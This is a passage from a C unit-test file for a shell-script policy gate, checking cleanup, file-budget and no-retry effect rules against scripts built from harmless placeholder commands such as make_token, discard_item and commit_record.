  check(gate, "true alpha; true beta", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 169);
  success_rule.first.path = success_rule.second.path = "/project/alpha";
  success_rule.first.path_length = success_rule.second.path_length =
      sizeof("/project/alpha") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &success_rule, 1) == SG_OK);
  check(gate, "true alpha", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 169);
  CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
  st_policy_free(always);
  /* A missing stop on normal failure can be ignored without also
   * erasing it from a later rule's completion proof. */
  sg_effect_rule_t success_exit = rule;
  success_exit.id = 171;
  success_exit.cleanup_exits = SG_EFFECT_CLEANUP_EXIT_SUCCESS;
  sg_effect_rule_t failure_exit = rule;
  failure_exit.id = 172;
  failure_exit.cleanup_exits = SG_EFFECT_CLEANUP_EXIT_FAILURE;
  const sg_effect_rule_t exit_modes[] = {success_exit, failure_exit};
  CHECK(sg_gate_set_effect_rules(gate, exit_modes, 2) == SG_OK);
  check(gate, "make_token alpha && { probe && clear_token alpha; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 172);
  CHECK(sg_gate_set_effect_rules(gate, &success_exit, 1) == SG_OK);
  check(gate, "make_token alpha && { probe && clear_token alpha; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "make_token alpha && true", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        171);
  check(gate, "make_token alpha && false", SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t terminal_exit = rule;
  terminal_exit.id = 173;
  terminal_exit.cleanup_exits = SG_EFFECT_CLEANUP_EXIT_TERMINATED;
  CHECK(sg_gate_set_effect_rules(gate, &terminal_exit, 1) == SG_OK);
  check(gate, "make_token alpha && true", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "make_token alpha && exit 0", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        173);
  check(gate, "make_token alpha && { clear_token alpha; exit 0; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  terminal_exit.cleanup_exits = 8;
  CHECK(sg_gate_set_effect_rules(gate, &terminal_exit, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(early);
  st_policy_free(late);
  st_policy_free(other);
  st_policy_free(clean);
  st_policy_free(create);
  st_policy_free(commands);
}

static void test_cleanup_many_singletons(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("make_token *");
  add_command_pattern(commands, "clear_token * *");
  add_command_pattern(commands, "probe");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *create = command_policy("make_token *");
  st_policy_t *clean = command_policy("clear_token * *");
  sg_effect_operand_model_t creator = {.shape_policy = create,
                                       .command = OPERAND_TEXT("make_token"),
                                       .argument = 1};
  sg_effect_operand_model_t cleaner = {.shape_policy = clean,
                                       .command = OPERAND_TEXT("clear_token"),
                                       .argument = 1};
  st_policy_t *variants[10];
  sg_effect_rule_t rules[10];
  for (size_t i = 0; i < 10; ++i) {
    char form[48];
    CHECK(snprintf(form, sizeof(form), "clear_token scratch %zu",
                   (i + 1u) % 10u) > 0);
    variants[i] = command_policy(form);
    rules[i] = (sg_effect_rule_t){
        .id = 210 + i,
        .action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT,
        .outcome = SG_VERDICT_DENY,
        .join = SG_EFFECT_JOIN_FILE,
        .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                  .path = "/project/scratch",
                  .path_length = sizeof("/project/scratch") - 1u,
                  .owner_policy = create,
                  .operand_model = &creator},
        .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                   .path = "/project/scratch",
                   .path_length = sizeof("/project/scratch") - 1u,
                   .owner_policy = variants[i],
                   .operand_model = &cleaner}};
  }
  add_command_pattern(variants[9], "clear_token scratch alternate");
  static const char *tail =
      "clear_token scratch 1; clear_token scratch 2; clear_token scratch 3; "
      "clear_token scratch 4; clear_token scratch 5; clear_token scratch 6; "
      "clear_token scratch 7; clear_token scratch 8; clear_token scratch 9";
  char script[512];
  CHECK(sg_gate_set_effect_rules(gate, rules, 10) == SG_OK);
  CHECK(snprintf(script, sizeof(script),
                 "make_token scratch; %s; "
                 "clear_token scratch 0",
                 tail) > 0);
  check(gate, script, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(snprintf(script, sizeof(script),
                 "clear_token scratch 0; "
                 "make_token scratch; %s",
                 tail) > 0);
  check(gate, script, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 219);
  /* The first nine queries promote the singleton index. The final rule
   * needs a set cut: neither arm's cleanup alone covers both completions. */
  CHECK(snprintf(script, sizeof(script),
                 "make_token scratch; %s; "
                 "if probe; then clear_token scratch 0; "
                 "else clear_token scratch alternate; fi",
                 tail) > 0);
  check(gate, script, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(snprintf(script, sizeof(script),
                 "make_token scratch; %s; "
                 "if probe; then clear_token scratch 0; else probe; fi",
                 tail) > 0);
  check(gate, script, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 219);
  st_policy_t *key_create = command_policy("make_token A");
  add_command_pattern(key_create, "make_token B");
  sg_effect_operand_model_t key_creator = creator;
  key_creator.shape_policy = key_create;
  sg_effect_rule_t warm[11];
  memcpy(warm, rules, sizeof(rules));
  warm[10] = (sg_effect_rule_t){.id = 220,
                                .action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT,
                                .outcome = SG_VERDICT_DENY,
                                .first = {.kind = SG_EFFECT_COMMAND_KEY,
                                          .owner_policy = key_create,
                                          .operand_model = &key_creator},
                                .second = {.kind = SG_EFFECT_COMMAND_KEY,
                                           .owner_policy = clean,
                                           .operand_model = &cleaner}};
  CHECK(sg_gate_set_effect_rules(gate, warm, 11) == SG_OK);
  const char *prefix = "make_token scratch";
  char mixed[1024];
  CHECK(snprintf(mixed, sizeof mixed,
                 "%s; %s; clear_token scratch 0; make_token A; make_token B; "
                 "clear_token B release; clear_token A release",
                 prefix, tail) > 0);
  check(gate, mixed, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(snprintf(
            mixed, sizeof mixed,
            "%s; %s; clear_token scratch 0; make_token A; make_token B; "
            "clear_token B release; if probe; then clear_token A release; fi",
            prefix, tail) > 0);
  sg_effect_result_t bypassed =
      check(gate, mixed, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 220);
  CHECK(graph.nodes[bypassed.first_owner].cmd.tokens[1][0] == 'A');
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 220);
  CHECK(snprintf(mixed, sizeof mixed,
                 "%s; %s; clear_token scratch 0; make_token A; make_token B; "
                 "clear_token B release",
                 prefix, tail) > 0);
  check(gate, mixed, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 220);
  CHECK(snprintf(mixed, sizeof mixed,
                 "%s; %s; clear_token scratch 0; make_token A; make_token B; "
                 "clear_token B release; if probe; then clear_token A one; "
                 "else clear_token A two; fi",
                 prefix, tail) > 0);
  check(gate, mixed, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(snprintf(mixed, sizeof mixed,
                 "%s; %s; clear_token scratch 0; make_token A; make_token B; "
                 "clear_token B release; if probe; then clear_token A one; "
                 "else probe; fi",
                 prefix, tail) > 0);
  check(gate, mixed, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 220);
  CHECK(snprintf(mixed, sizeof mixed,
                 "%s; %s; clear_token scratch 0; clear_token A release; "
                 "make_token A; make_token B; clear_token B release",
                 prefix, tail) > 0);
  check(gate, mixed, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 220);
  sg_gate_free(gate);
  st_policy_free(key_create);
  for (size_t i = 0; i < 10; ++i)
    st_policy_free(variants[i]);
  st_policy_free(clean);
  st_policy_free(create);
  st_policy_free(commands);
}

static void test_single_file_budget(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("discard_item *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "exit 0");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *discard = command_policy("discard_item *");
  sg_effect_operand_model_t model = {.shape_policy = discard,
                                     .command = OPERAND_TEXT("discard_item"),
                                     .argument = 1};
  sg_effect_rule_t rule = {
      .id = 143,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                .owner_policy = discard,
                .operand_model = &model},
      .action = SG_EFFECT_REQUIRE_SINGLE_FILE_TARGET,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  const char *const covered[] = {
      "probe",
      "discard_item a; discard_item ./a; discard_item /project/a",
      "if probe; then discard_item a; else discard_item b; fi",
      "if probe; then discard_item a; exit 0; fi; discard_item b",
      "exit 0; discard_item a; discard_item b",
  };
  for (size_t i = 0; i < sizeof(covered) / sizeof(*covered); ++i)
    check(gate, covered[i], SG_EFFECT_NO_MATCH, 0, 0);

  const char *const unproved[] = {
      "discard_item a; discard_item b",
      "if probe; then discard_item a; else discard_item b; fi; discard_item a",
      "if probe; then discard_item a; fi; discard_item b",
      "discard_item a | discard_item a",
      "discard_item \"$target\"",
  };
  for (size_t i = 0; i < sizeof(unproved) / sizeof(*unproved); ++i) {
    sg_effect_result_t got =
        check(gate, unproved[i], SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 143);
    CHECK(graph.nodes[got.first_owner].cmd.token_lens[0] == 12);
    CHECK(!memcmp(graph.nodes[got.first_owner].cmd.tokens[0], "discard_item",
                  12));
    CHECK(sg_result_deciding_policy(&result).effect_rule_id == 143);
  }
  rule.first.path = "/project/a";
  rule.first.path_length = sizeof("/project/a") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.first.path = NULL;
  rule.first.path_length = 0;
  rule.join = SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);

  st_policy_t *branches = command_policy("discard_item a");
  add_command_pattern(branches, "discard_item b");
  sg_effect_rule_t paired[] = {rule, rule, rule};
  for (size_t j = 0; j < 3; ++j) {
    paired[j].id = 160 + j;
    paired[j].join = 0;
  }
  paired[0].first.owner_policy = branches;
  paired[1].first.owner_policy = branches;
  CHECK(sg_gate_set_effect_rules(gate, paired, 3) == SG_OK);
  check(
      gate,
      "if probe; then discard_item a; else discard_item b; fi; discard_item c",
      SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 162);
  sg_gate_free(gate);
  st_policy_free(branches);
  st_policy_free(discard);
  st_policy_free(commands);
}

static void test_two_file_budget(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("discard_item *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "exit 0");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *discard = command_policy("discard_item *");
  const sg_effect_operand_model_t model = {
      .shape_policy = discard,
      .command = OPERAND_TEXT("discard_item"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 405,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                .owner_policy = discard,
                .operand_model = &model},
      .action = SG_EFFECT_REQUIRE_AT_MOST_TWO_FILE_TARGETS,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate,
        "if probe; then { discard_item a; true; }; "
        "else { discard_item b; true; }; fi; discard_item c",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then { discard_item a; discard_item b; }; "
        "else { discard_item b; true; }; fi; discard_item c",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 405);
  const char *const covered[] = {
      "probe",
      "discard_item a; discard_item b",
      "discard_item a; discard_item b; false && discard_item c",
      "discard_item a; discard_item b; discard_item ./a; discard_item "
      "/project/b",
      "if probe; then discard_item a; else discard_item b; fi; discard_item c",
      "if probe; then discard_item a; discard_item b; exit 0; fi; discard_item "
      "c",
      "exit 0; discard_item a; discard_item b; discard_item c",
  };
  for (size_t j = 0; j < sizeof covered / sizeof *covered; ++j)
    check(gate, covered[j], SG_EFFECT_NO_MATCH, 0, 0);
  const char *const unproved[] = {
      "discard_item a; discard_item b; discard_item c",
      "discard_item a; discard_item b; ! false && discard_item c",
      "discard_item a && discard_item b || discard_item c",
      "if probe; then discard_item a; discard_item b; else discard_item a; fi; "
      "discard_item c",
      "if probe; then discard_item a; discard_item b; else discard_item a; "
      "discard_item c; fi; discard_item b",
  };
  for (size_t j = 0; j < sizeof unproved / sizeof *unproved; ++j) {
    sg_effect_result_t got =
        check(gate, unproved[j], SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 405);
    const char *last = unproved[j];
    for (const char *next = last; (next = strstr(next, "discard_item"));)
      last = next++;
    CHECK(graph.nodes[got.first_owner].cmd.tokens[0] == last);
    CHECK(sg_result_deciding_policy(&result).effect_rule_id == 405);
  }
  check(gate, "discard_item \"$target\"", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        405);
  check(gate, "discard_item a | discard_item b", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 405);
  rule.action = SG_EFFECT_REQUIRE_AT_MOST_THREE_FILE_TARGETS;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate,
        "if probe; then discard_item a; discard_item b; "
        "else discard_item c; discard_item d; fi; discard_item e",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(
      gate,
      "if probe; then discard_item a; discard_item b; "
      "else discard_item c; discard_item d; fi; discard_item a; discard_item b",
      SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 405);
  rule.action = SG_EFFECT_REQUIRE_AT_MOST_TWO_FILE_TARGETS;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  rule.first.path = "/project/a";
  rule.first.path_length = sizeof("/project/a") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.first.path = NULL;
  rule.first.path_length = 0;
  rule.join = SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.join = 0;
  /* A failed replacement leaves the installed rule intact. */
  check(gate, "discard_item a; discard_item b; discard_item c",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 405);
  /* Passing one route proof must not satisfy another, even when both
   * rules reuse the exact same label census. */
  sg_effect_rule_t same[] = {rule, rule, rule};
  same[1].id = 406;
  same[1].action = SG_EFFECT_REQUIRE_NO_FILE_RETRY;
  same[2].id = 407;
  same[2].action = SG_EFFECT_REQUIRE_SINGLE_FILE_TARGET;
  CHECK(sg_gate_set_effect_rules(gate, same, 3) == SG_OK);
  check(gate, "discard_item a; discard_item b", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 407);
  check(gate, "discard_item a; discard_item b; discard_item a",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 406);
  check(gate, "discard_item a; discard_item b; discard_item c",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 405);
  /* A retry rule that passes can build the shared order before a budget
   * uses it. No result from the prior rule substitutes for the new proof. */
  same[0] = same[1];
  same[0].id = 405;
  same[1] = rule;
  same[1].id = 406;
  CHECK(sg_gate_set_effect_rules(gate, same, 2) == SG_OK);
  check(gate, "discard_item a; discard_item b; discard_item c",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 406);
  check(gate,
        "if probe; then discard_item a; else discard_item b; fi; "
        "discard_item c",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "discard_item a; discard_item b; true <settings || discard_item c",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 406);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 406);
  check(gate, "discard_item a; discard_item b; true || discard_item c",
        SG_EFFECT_NO_MATCH, 0, 0);
  /* Use the existing predicate-pipeline status graph. A branch skipped
   * by the composite result does not consume any route's budget. */
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  check(gate,
        "discard_item a; discard_item b; "
        "[[ a == a ]] | [[ b != b ]] && discard_item c",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "discard_item a; discard_item b; "
        "! [[ a == a ]] | [[ b != b ]] && discard_item c",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 405);
  CHECK(sg_gate_set_reject_mask(
            gate, SG_REJECT_MASK_DEFAULT &
                      ~(SHELL_FEAT_CONDITIONALS | SHELL_FEAT_ARITH)) == SG_OK);
  check(gate,
        "discard_item a; discard_item b; ! (( 1 )) >receipt && discard_item c",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "discard_item a; discard_item b; (( 1 )) >receipt || discard_item c",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 405);
  sg_gate_free(gate);
  st_policy_free(discard);
  st_policy_free(commands);
}

static void test_two_target_order_promotion(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("discard_item *");
  add_command_pattern(commands, "probe");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *alternatives[2] = {command_policy("discard_item a"),
                                  command_policy("discard_item a")};
  add_command_pattern(alternatives[0], "discard_item b");
  add_command_pattern(alternatives[1], "discard_item b");
  add_command_pattern(alternatives[0], "discard_item c");
  add_command_pattern(alternatives[1], "discard_item d");
  const sg_effect_operand_model_t model = {
      .shape_policy = commands,
      .command = OPERAND_TEXT("discard_item"),
      .argument = 1,
  };
  sg_effect_rule_t rules[17];
  for (size_t j = 0; j < sizeof rules / sizeof *rules; ++j)
    rules[j] = (sg_effect_rule_t){
        .id = 600 + j,
        .outcome = SG_VERDICT_DENY,
        .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                  .owner_policy = alternatives[j % 2u],
                  .operand_model = &model},
        .action = SG_EFFECT_REQUIRE_AT_MOST_TWO_FILE_TARGETS,
    };
  const char source[] = "if probe; then discard_item a; else discard_item b; "
                        "fi; discard_item c; discard_item d";
  CHECK(sg_gate_set_effect_rules(gate, rules, 16) == SG_OK);
  check(gate, source, SG_EFFECT_NO_MATCH, 0, 0);
  rules[16].first.owner_policy = commands;
  CHECK(sg_gate_set_effect_rules(gate, rules, 17) == SG_OK);
  sg_effect_result_t got =
      check(gate, source, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 616);
  CHECK(graph.nodes[got.first_owner].cmd.tokens[0] == strrchr(source, ';') + 2);
  sg_gate_free(gate);
  st_policy_free(alternatives[0]);
  st_policy_free(alternatives[1]);
  st_policy_free(commands);
}

static void test_file_retry_routes(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("commit_record *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "exit 0");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *subject = command_policy("commit_record *");
  const sg_effect_operand_model_t model = {
      .shape_policy = subject,
      .command = OPERAND_TEXT("commit_record"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 401,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                .owner_policy = subject,
                .operand_model = &model},
      .action = SG_EFFECT_REQUIRE_NO_FILE_RETRY,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  const char *const covered[] = {
      "probe",
      "commit_record a",
      "commit_record a; commit_record b",
      "if probe; then commit_record a; else commit_record a; fi",
      "if probe; then commit_record a; exit 0; fi; commit_record a",
      "exit 0; commit_record a; commit_record a",
  };
  for (size_t i = 0; i < sizeof(covered) / sizeof(*covered); ++i)
    check(gate, covered[i], SG_EFFECT_NO_MATCH, 0, 0);

  const char *const unproved[] = {
      "commit_record a; commit_record ./a",
      "commit_record a || commit_record /project/a",
      "commit_record a && commit_record /project/a",
      "! commit_record a && commit_record ./a",
      ("if probe; then commit_record a; else commit_record b; fi; "
       "commit_record a"),
  };
  for (size_t i = 0; i < sizeof(unproved) / sizeof(*unproved); ++i) {
    sg_effect_result_t got =
        check(gate, unproved[i], SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 401);
    const char *last = unproved[i];
    for (const char *next = last; (next = strstr(next, "commit_record"));)
      last = next++;
    CHECK(graph.nodes[got.first_owner].cmd.tokens[0] == last);
    CHECK(sg_result_deciding_policy(&result).effect_rule_id == 401);
  }
  /* A fixed path selects only that lexical identity. An unresolved
   * operand is not a proven nonmatch and a pipeline remains unsupported. */
  rule.first.path = "/project/a";
  rule.first.path_length = sizeof("/project/a") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "commit_record b; commit_record ./b", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "commit_record a; commit_record ./a", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 401);
  check(gate, "commit_record \"$target\"", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        401);
  check(gate, "commit_record a | commit_record a", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 401);
  rule.first.path = NULL;
  rule.first.path_length = 0;
  rule.join = SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.join = 0;

  /* A proof of no retry does not also prove a one-distinct-file budget.
   * Copied model records compare by their content, not their addresses. */
  sg_effect_operand_model_t copy = model;
  sg_effect_rule_t combined[] = {rule, rule};
  combined[1].id = 402;
  combined[1].first.operand_model = &copy;
  combined[1].action = SG_EFFECT_REQUIRE_SINGLE_FILE_TARGET;
  CHECK(sg_gate_set_effect_rules(gate, combined, 2) == SG_OK);
  check(gate, "commit_record a; commit_record b", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 402);

  /* A structurally similar selector with another operand slot must never
   * inherit the first selector's successful census or proof. */
  st_policy_t *two_operands = command_policy("commit_record * *");
  sg_effect_operand_model_t pair[] = {model, model};
  pair[0].shape_policy = pair[1].shape_policy = two_operands;
  pair[1].argument = 2;
  for (size_t j = 0; j < 2; ++j) {
    combined[j].first.owner_policy = two_operands;
    combined[j].first.operand_model = &pair[j];
    combined[j].action = SG_EFFECT_REQUIRE_NO_FILE_RETRY;
  }
  CHECK(sg_gate_add_policy_borrowed(gate, two_operands, SG_VERDICT_ALLOW) ==
        SG_OK);
  CHECK(sg_gate_set_effect_rules(gate, combined, 2) == SG_OK);
  check(gate, "commit_record a x; commit_record b x", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 402);
  sg_gate_free(gate);
  st_policy_free(two_operands);
  st_policy_free(subject);
  st_policy_free(commands);
}

static void test_command_retry_class(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("publish new");
  add_command_pattern(commands, "submit new");
  add_command_pattern(commands, "publish deduplicated");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *transition = command_policy("publish new");
  add_command_pattern(transition, "submit new");
  sg_effect_rule_t rule = {
      .id = 403,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = transition},
      .action = SG_EFFECT_REQUIRE_NO_COMMAND_RETRY,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "if probe; then publish new; else submit new; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish deduplicated; publish new; publish deduplicated",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish new || submit new", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        403);
  check(gate, "publish new; submit new", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        403);
  check(gate, "publish new; false && submit new", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish new; true && submit new", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 403);
  check(gate, "publish new; true <config || submit new", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 403);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_ARITH) == SG_OK);
  check(gate, "publish new; ! (( 1 )) >receipt && submit new",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "publish new; ! (( 0 )) >receipt && submit new",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 403);
  check(gate,
        "if probe; then { publish new; true; }; "
        "else { submit new; true; }; fi; publish deduplicated",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then { publish new; true; }; "
        "else { submit new; true; }; fi; submit new",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 403);
  rule.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(transition);
  st_policy_free(commands);
}

static void test_retry_schedule_promotion(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("task *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const char *const patterns[] = {"task A", "task B", "task C", "task D",
                                  "task E"};
  st_policy_t *subjects[5];
  sg_effect_rule_t rules[5];
  for (size_t i = 0; i < 5; ++i) {
    subjects[i] = command_policy(patterns[i]);
    rules[i] = (sg_effect_rule_t){
        .id = 740 + i,
        .outcome = SG_VERDICT_DENY,
        .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = subjects[i]},
        .action = SG_EFFECT_REQUIRE_NO_COMMAND_RETRY,
    };
  }
  CHECK(sg_gate_set_effect_rules(gate, rules, 5) == SG_OK);
  check(gate, "task A; task B; task C; task D; task E", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate,
        "task A; task B; task C; task D; "
        "if probe; then task E; else task E; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "task A; task B; task C; task D; task E; false && task E",
        SG_EFFECT_NO_MATCH, 0, 0);
  const char *repeated = "task A; task B; task C; task D; task E; task E";
  sg_effect_result_t witness =
      check(gate, repeated, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 744);
  CHECK(graph.nodes[witness.first_owner].cmd.tokens[0] ==
        strrchr(repeated, ';') + 2);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 744);

  /* Each distinct command-policy identity selects the same invocation.
   * Interleave another selector to replace the label memo. */
  st_policy_t *also_a = command_policy("task A");
  rules[2].first.owner_policy = also_a;
  CHECK(sg_gate_set_effect_rules(gate, rules, 5) == SG_OK);
  check(gate, "task A; task B; task D; task E", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, repeated, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 744);
  /* Between script evaluations the same point ID can have another
   * meaning. No singleton or warm facts belong to the installed policy. */
  check(gate, "task A; task A; task B; task D; task E", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 740);
  check(gate, "task A; task B; task D; task E", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  for (size_t i = 0; i < 5; ++i)
    st_policy_free(subjects[i]);
  st_policy_free(also_a);
  st_policy_free(commands);
}

static void test_keyed_command_retry(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("submit_job *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "true");
  st_policy_t *owner = command_policy("submit_job *");
  st_policy_t *shape = command_policy("submit_job *");
  add_command_pattern(commands, "submit_job * *");
  add_command_pattern(owner, "submit_job * *");
  add_command_pattern(shape, "submit_job * *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
